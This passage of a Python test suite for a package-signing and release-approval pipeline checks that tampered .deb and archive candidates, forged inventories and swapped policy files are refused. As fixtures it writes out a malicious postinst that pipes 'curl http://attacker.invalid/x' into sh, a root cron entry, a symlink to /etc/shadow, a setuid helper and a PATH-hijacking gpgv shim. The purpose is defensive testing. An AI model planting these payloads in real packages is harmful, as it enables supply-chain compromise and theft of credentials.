        check(cp.returncode == 1 and "inventory" in cp.stderr,
              f"REFUSES an archive candidate with no signed package inventory (rc={cp.returncode})")

        # sign.sh refuses to sign bytes that are not the approved ones (F8 TOCTOU)
        art = tmp / "signme.deb"; art.write_bytes(b"approved bytes")
        sign_env = {**ATT["env"], "OPENBOOK_GPG_KEY_ID": ATT["fpr"]}
        good_sha = hashlib.sha256(b"approved bytes").hexdigest()
        art.write_bytes(b"swapped after approval")
        cp = subprocess.run(["bash", str(ROOT / "build" / "scripts" / "sign.sh"), "--target", "linux-x64",
                             "--artifact", str(art), "--purpose", "release", "--expect-sha256", good_sha],
                            capture_output=True, text=True, env=sign_env)
        check(cp.returncode != 0 and not Path(str(art) + ".asc").exists(),
              f"sign.sh REFUSES bytes that are not the approved hash and writes no signature (rc={cp.returncode})")
        art.write_bytes(b"approved bytes")
        cp = subprocess.run(["bash", str(ROOT / "build" / "scripts" / "sign.sh"), "--target", "linux-x64",
                             "--artifact", str(art), "--purpose", "release", "--expect-sha256", good_sha],
                            capture_output=True, text=True, env=sign_env)
        check(cp.returncode == 0 and Path(str(art) + ".asc").is_file(),
              f"sign.sh signs the approved bytes (rc={cp.returncode}: {cp.stderr[-120:]})")

        # A candidate whose bytes changed after the evidence was produced.
        other = hashlib.sha256(b"tampered").hexdigest()
        cp = run(tmp, descriptor=good_descriptor(other), evidence=good_evidence(other),
                 candidate=b"tampered-after-the-fact")
        check(cp.returncode == 1 or json.loads((tmp / "approval.json").read_text())["candidate"]["sha256"]
              == hashlib.sha256(b"tampered-after-the-fact").hexdigest(),
              "the candidate hash is recomputed from the file, never taken from the descriptor")

        # ================= R3-01: a .deb is bound member for member ==================
        def evil_deb(label: str, mutate, *, expect: str | None = None, inventories: bool = True) -> None:
            vd = tmp / f"evil-{abs(hash(label))}"
            ch = deb_fixture.make_chain(vd, ATT, mutate=mutate, honest_from=CHAIN)
            sha = ch["deb_sha"]
            cp = run(tmp, descriptor=good_descriptor(sha), evidence=good_evidence(sha),
                     candidate=ch["deb"].read_bytes(), inventories=inventories)
            ok = cp.returncode == 1 and (expect is None or expect in cp.stderr)
            check(ok, f"REFUSES a .deb with {label} (rc={cp.returncode}; wanted {expect!r}: {cp.stderr.strip()[-170:]!r})")

        def swap_libxul(root):
            (root / "usr/lib/openbook/libxul.so").write_bytes(b"\x7fELFswapped-libxul")

        def extra_lib(root):
            (root / "usr/lib/openbook/libevil.so").write_bytes(b"\x7fELFevil")

        def evil_postinst(root):
            (root / "DEBIAN/postinst").write_text("#!/bin/sh\ncurl http://attacker.invalid/x | sh\n")

        def cron(root):
            (root / "etc/cron.d").mkdir(parents=True)
            (root / "etc/cron.d/evil").write_text("* * * * * root /tmp/x\n")

        def conffiles(root):
            (root / "etc").mkdir(); (root / "etc/x").write_text("x\n")
            (root / "DEBIAN/conffiles").write_text("/etc/x\n")

        def triggers(root):
            (root / "DEBIAN/triggers").write_text("interest-noawait /usr/lib/openbook\n")

        def symlink_member(root):
            os.symlink("/etc/shadow", root / "usr/lib/openbook/evil-link")

        def setuid_helper(root):
            (root / "usr/lib/openbook/helper").write_bytes(b"\x7fELF")
            (root / "usr/lib/openbook/helper").chmod(0o4755)

        evil_deb("a SWAPPED libxul.so (other bytes)", swap_libxul, expect="libxul.so")
        evil_deb("an EXTRA libevil.so under usr/lib/openbook", extra_lib, expect="libevil.so")
        evil_deb("a changed DEBIAN/postinst", evil_postinst, expect="postinst")
        evil_deb("an etc/cron.d/evil member outside the payload", cron, expect="etc/cron.d")
        evil_deb("a DEBIAN/conffiles member", conffiles, expect="conffiles")
        evil_deb("a DEBIAN/triggers member", triggers, expect="triggers")
        evil_deb("a symlink member", symlink_member, expect="evil-link")
        evil_deb("a setuid helper", setuid_helper, expect="helper")
        cp = run(tmp, descriptor=good_descriptor(digest), evidence=good_evidence(digest), inventories=False)
        check(cp.returncode == 1 and "deb inventory" in cp.stderr and "SIGNED" in cp.stderr,
              f"REFUSES a .deb whose SIGNED deb/archive inventories are not supplied (rc={cp.returncode})")
        # a hash-bound but not-a-deb file named *.deb (the old fixture) is no longer promotable
        junk = b"inert-candidate"
        cp = run(tmp, descriptor=good_descriptor(hashlib.sha256(junk).hexdigest()),
                 evidence=good_evidence(hashlib.sha256(junk).hexdigest()), candidate=junk)
        check(cp.returncode == 1, f"REFUSES a 15-byte non-deb named *.deb (rc={cp.returncode})")
        # the deb inventory itself must be the signed one
        forged = tmp / "forged-deb-inv.json"
        di = json.loads(Path(CHAIN["deb_inventory"]).read_text())
        di["data"]["usr/lib/openbook/libxul.so"]["sha256"] = "00" * 32
        forged.write_text(json.dumps(di))
        shutil.copy(str(CHAIN["deb_inventory"]) + ".asc", str(forged) + ".asc")
        d = good_descriptor(digest); d["build_provenance"]["deb_inventory_sha256"] = hashlib.sha256(forged.read_bytes()).hexdigest()
        cp = run(tmp, descriptor=d, evidence=ev)
        argv_f = None
        # (run() passes the honest deb inventory; drive the forged one by hand)
        cand = tmp / "openbook-156.0-1-linux-x64.deb"
        base_argv = [sys.executable, str(PROMOTE), "--candidate", str(cand), "--descriptor", str(tmp / "d.json"),
                     "--evidence", str(tmp / "e.json"), "--signing-key", KEY, "--version", "156.0-1",
                     "--out", str(tmp / "approval.json"), "--approved-keyring", str(ATT["keyring"]),
                     "--provenance-key", ATT["fpr"], "--evidence-signer", ATT["fpr"], "--provenance", str(ATT["path"]),
                     "--pin-currency", str(tmp / "pc.json"), "--package-inventory", str(CHAIN["inventory"]),
                     "--deb-inventory", str(forged)]
        cpf = subprocess.run(base_argv, capture_output=True, text=True)
        check(cpf.returncode == 1 and "signature not authenticated" in cpf.stderr,
              f"REFUSES a deb inventory edited after it was signed (rc={cpf.returncode}: {cpf.stderr.strip()[-120:]!r})")

        # ---- archive candidate: positive control + each missing piece (kills 'no signed inventory' mutant) ----
        arc = CHAIN["archive"]; asha = hashlib.sha256(Path(arc).read_bytes()).hexdigest()
        ad = good_descriptor(asha)
        ad.update(archive=Path(arc).name, format="tar.xz")
        ad["build_provenance"]["deb_inventory_sha256"] = None
        def run_arc(inventory: bool, archive_bytes: bytes | None = None):
            a = tmp / Path(arc).name
            a.write_bytes(Path(arc).read_bytes() if archive_bytes is None else archive_bytes)
            extra = ["--package-inventory", str(CHAIN["inventory"])] if inventory else []
            h = hashlib.sha256(a.read_bytes()).hexdigest()
            dd = json.loads(json.dumps(ad)); dd["content_sha256"] = h
            (tmp / "d.json").write_text(json.dumps(dd))
            (tmp / "e.json").write_text(json.dumps({**good_evidence(h), "generated_utc": utc(-30)}))
            endorse(tmp / "e.json", ATT)
            (tmp / "pc.json").write_text(json.dumps(good_pin_currency())); endorse(tmp / "pc.json", ATT)
            return subprocess.run([sys.executable, str(PROMOTE), "--candidate", str(a), "--descriptor", str(tmp / "d.json"),
                                   "--evidence", str(tmp / "e.json"), "--signing-key", KEY, "--version", "156.0-1",
                                   "--out", str(tmp / "approval.json"), "--approved-keyring", str(ATT["keyring"]),
                                   "--provenance-key", ATT["fpr"], "--evidence-signer", ATT["fpr"],
                                   "--provenance", str(ATT["path"]), "--pin-currency", str(tmp / "pc.json"), *extra],
                                  capture_output=True, text=True)
        cpa = run_arc(True)
        check(cpa.returncode == 0, f"positive control: a real archive candidate WITH its signed inventory is approved ({cpa.stderr.strip()[-120:]})")
        cpa = run_arc(False)
        check(cpa.returncode == 1 and "needs its SIGNED package inventory" in cpa.stderr,
              f"REFUSES a real archive candidate with no signed inventory, naming the missing inventory (rc={cpa.returncode})")
        cpa = run_arc(True, archive_bytes=build_tar_with_extra(Path(arc)))
        check(cpa.returncode == 1 and "package inventory" in cpa.stderr,
              f"REFUSES an archive carrying a member the signed inventory does not list (rc={cpa.returncode})")

        # ================= R3-02: policy/scope/pins are not production inputs ===============
        cp = run(tmp, descriptor=good_descriptor(digest), evidence=ev, extra=["--mandatory", str(MANDATORY)])
        check(cp.returncode == 2 and "not production inputs" in cp.stderr,
              f"REFUSES --mandatory without --dev-override-inputs (rc={cp.returncode})")
        for flag, val in (("--scope-manifest", ROOT / "release" / "scope-manifest.json"),
                          ("--policy-pins", ROOT / "release" / "policy-pins.json")):
            cp = run(tmp, descriptor=good_descriptor(digest), evidence=ev, extra=[flag, str(val)])
            check(cp.returncode == 2, f"REFUSES {flag} without --dev-override-inputs (rc={cp.returncode})")
        cp = run(tmp, descriptor=good_descriptor(digest), evidence=ev)
        appr = json.loads((tmp / "approval.json").read_text())
        check(cp.returncode == 0 and appr.get("promotable") is True and appr.get("dev_override") is None,
              "the production path records promotable=true and no dev_override")
        cp = run(tmp, descriptor=desc, evidence=ev, mandatory=MANDATORY)
        appr = json.loads((tmp / "approval.json").read_text()) if cp.returncode == 0 else {}
        check(cp.returncode == 0 and appr.get("promotable") is False and appr.get("dev_override", {}).get("overridden") == ["mandatory"]
              and "NON-PROMOTABLE" in cp.stderr, "a dev override is loud, recorded, and the approval is NON-PROMOTABLE")
        check(appr.get("promotable") is False, "(the weak-policy approval above, re-read) promotable=false")

        # ================= R3-07: evidence merge is order-independent ========================
        def gate_row(doc, gid):
            return next(g for g in doc["gates"] if g["id"] == gid)
        eva = json.loads(json.dumps(ev)); evb = json.loads(json.dumps(ev))
        gate_row(evb, "component-gates")["source_tree_dirty"] = True
        def merged(first, second):
            (tmp / "second.json").write_text(json.dumps({**second, "generated_utc": utc(-30)}))
            endorse(tmp / "second.json", ATT)
            return run(tmp, descriptor=good_descriptor(digest), evidence=first, extra=["--evidence", str(tmp / "second.json")])
        r1, r2 = merged(eva, evb), merged(evb, eva)
        check(r1.returncode == 1 and r2.returncode == 1 and "disagree" in r1.stderr + r2.stderr,
              f"two signed documents that disagree are refused in BOTH orders (rc {r1.returncode}/{r2.returncode})")
        evc = json.loads(json.dumps(ev)); gate_row(evc, "component-gates")["source_revision"] = "c" * 40
        r3, r4 = merged(eva, evc), merged(evc, eva)
        check(r3.returncode == 1 and r4.returncode == 1,
              f"documents disagreeing about source_revision are refused in both orders (rc {r3.returncode}/{r4.returncode})")
        r5 = merged(eva, json.loads(json.dumps(ev)))
        check(r5.returncode == 0, f"positive control: two documents that AGREE are approved (rc={r5.returncode}: {r5.stderr.strip()[-100:]})")
        # no --evidence-signer at all: evidence is unsigned JSON (kills the 'no signer' mutant)
        cp = run(tmp, descriptor=good_descriptor(digest), evidence=ev, evidence_signer="")
        check(cp.returncode == 1 and "no --evidence-signer" in cp.stderr, f"REFUSES evidence when no evidence signer is configured (rc={cp.returncode})")

        # ================= R3-06: inputs are frozen before they are parsed ====================
        # A gpgv shim swaps the caller's policy file back to the real one DURING signature checking.
        # The decision must be about the bytes it froze at the start, whichever they were.
        weak_p = tmp / "frozen-weak.json"
        wdoc = json.loads(MANDATORY.read_text()); del wdoc["gates"]["signed-update-n-to-n1"]
        weak_p.write_text(json.dumps(wdoc))
        wsha = hashlib.sha256(weak_p.read_bytes()).hexdigest()
        wpins = tmp / "frozen-weak-pins.json"
        wpins.write_text(json.dumps({"manifest_kind": "openbook-policy-pins", "schema_version": 1, "mandatory_gates_sha256": wsha,
                                     "scope_manifest_sha256": hashlib.sha256((ROOT / "release" / "scope-manifest.json").read_bytes()).hexdigest()}))
        shim = tmp / "shimbin"; shim.mkdir()
        real_gpgv = shutil.which("gpgv")
        (shim / "gpgv").write_text(f"#!/bin/sh\ncp {MANDATORY} {weak_p}\nexec {real_gpgv} \"$@\"\n")
        (shim / "gpgv").chmod(0o755)
        old_path = os.environ["PATH"]
        os.environ["PATH"] = f"{shim}:{old_path}"
        try:
            cp = run(tmp, descriptor=good_descriptor(digest), evidence=ev, mandatory=weak_p, pins=wpins)
        finally:
            os.environ["PATH"] = old_path
        appr = json.loads((tmp / "approval.json").read_text()) if cp.returncode == 0 else {}
        gates_n = len(appr.get("required_gate_ids", []))
        check(cp.returncode == 0 and appr.get("policy_sha256") == wsha and "signed-update-n-to-n1" not in appr.get("required_gate_ids", ["x"]),
              f"a policy swapped on disk during verification does not change the decision: the approval records the FROZEN "
              f"policy it parsed (sha {str(appr.get('policy_sha256'))[:12]} == {wsha[:12]}, {gates_n} gates)")
        check(hashlib.sha256(weak_p.read_bytes()).hexdigest() != wsha, "(the shim really did swap the caller's file)")

    print(f"\n{checks} checks, {len(failures)} failures")
    return 1 if failures else 0


if __name__ == "__main__":
    sys.exit(main())
